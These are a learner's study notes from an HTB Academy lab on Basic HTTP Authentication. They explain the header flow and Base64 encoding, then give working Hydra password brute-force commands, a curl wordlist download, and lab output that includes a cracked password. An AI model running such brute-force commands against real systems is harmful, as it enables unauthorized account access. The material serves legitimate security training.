# Basic HTTP Authentication: Study Notes

> Source: HTB Academy, Login Brute Forcing (Basic HTTP Authentication)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. What Is Basic HTTP Authentication?

- A **rudimentary but common** method for securing web resources, often called **Basic Auth**.
- Easy to implement, but has **inherent security vulnerabilities** that make it a common brute-force target.
- Works as a **challenge-response protocol**: the server demands credentials before granting access.

---

## 2. How Basic Auth Works (Flow)

1. **User requests a restricted resource.**
2. **Server responds** with `401 Unauthorized` + a `WWW-Authenticate` header.
3. **Browser prompts** the user for username/password via a login dialog.
4. **Browser combines credentials**: `username:password` (colon-separated).
5. **Encodes the string in Base64.**
6. **Sends it** in the `Authorization` header on subsequent requests, formatted as:
   ```
   Authorization: Basic <encoded_credentials>
   ```
7. **Server decodes** the Base64 string, verifies against its credential store, and **grants or denies access**.

### Example request
```http
GET /protected_resource HTTP/1.1
Host: www.example.com
Authorization: Basic YWxpY2U6c2VjcmV0MTIz
```

> **Important security note:** Base64 is **encoding, not encryption** — it's trivially reversible. Basic Auth should always run over **HTTPS**; over plain HTTP, credentials are effectively sent in the clear.

---

## 3. Exploiting Basic Auth with Hydra

### Scenario
- Target uses Basic HTTP Authentication.
- **Username is already known**: `basic-auth-user`.
- Goal: **brute-force only the password** using the `http-get` Hydra service.

### Step 1: Get a wordlist
```bash
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/56a39ab9a70a89b56d66dad8bdffb887fba1260e/Passwords/2023-200_most_used_passwords.txt
```

### Step 2: Run Hydra
```bash
hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt 127.0.0.1 http-get / -s 81
```

### Command breakdown

| Part | Meaning |
|---|---|
| `-l basic-auth-user` | Single, known username |
| `-P 2023-200_most_used_passwords.txt` | Wordlist of candidate passwords |
| `127.0.0.1` | Target IP (localhost in this lab) |
| `http-get /` | Service module: HTTP GET requests, targeting root path `/` |
| `-s 81` | Overrides default port → target is on port **81** |

### Example output
```
[DATA] max 16 tasks per 1 server, overall 16 tasks, 200 login tries (l:1/p:200), ~13 tries per task
[DATA] attacking http-get://127.0.0.1:81/
[81][http-get] host: 127.0.0.1   login: basic-auth-user   password: ...
1 of 1 target successfully completed, 1 valid password found
```

- Hydra tries each of the 200 passwords from the wordlist against the known username.
- Reports the host, port, login, and the **cracked password** on success.
- With the password found, you can log in to the site and retrieve the flag.

---

## 4. Why Knowing the Username Helps

- Known username = **half the attack surface eliminated** (echoes the default-credentials section from earlier).
- Lets you use `-l` (single value) instead of `-L` (username file), which:
  - Shrinks total login attempts from `usernames × passwords` down to just `passwords`.
  - Makes the attack **faster and more focused**.

---

## 5. Connecting to Earlier Concepts

- This is a direct, practical application of **Hydra's `http-get` module** (seen in the Hydra section's service table).
- Uses `-s PORT` the same way as the earlier **FTP on a non-standard port** example.
- Uses a **targeted, curated wordlist** (`2023-200_most_used_passwords.txt`) — same wordlist referenced in the Dictionary Attacks section.

---

## 6. Key Terms (Glossary)

- **Basic Auth**: HTTP authentication scheme using Base64-encoded `username:password` in the `Authorization` header
- **`401 Unauthorized`**: HTTP status code indicating authentication is required
- **`WWW-Authenticate` header**: tells the client which auth scheme to use (here, `Basic`)
- **`Authorization` header**: carries the client's credentials on each authenticated request
- **Base64**: encoding scheme (not encryption) used to represent the `username:password` string as text

---

## 7. To Work On

- [ ] Run the exact Hydra command against the HTB lab instance and retrieve the flag
- [ ] Manually decode a Base64 `Authorization` header value to see the raw `username:password` string
- [ ] Try the same attack with an unknown username using `-L` instead of `-l` and compare time taken
- [ ] Inspect Basic Auth traffic in Burp Suite / browser dev tools to see the header live
- [ ] Note: confirm whether the lab target runs over HTTP or HTTPS and consider the implications either way
- [ ] Review how `401` + `WWW-Authenticate` differs from form-based login flows (POST to `/login`) covered in earlier sections

## 8. My Notes

Question 1
After successfully brute-forcing, and then logging into the target, what is the full flag you find?

> hydra -l basic-auth-user -P /home/checkmate/Downloads/SecLists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt 154.57.164.74 http-get / -s 43360

[43360][http-get] host: 154.57.164.74   login: basic-auth-user   password: Password@123
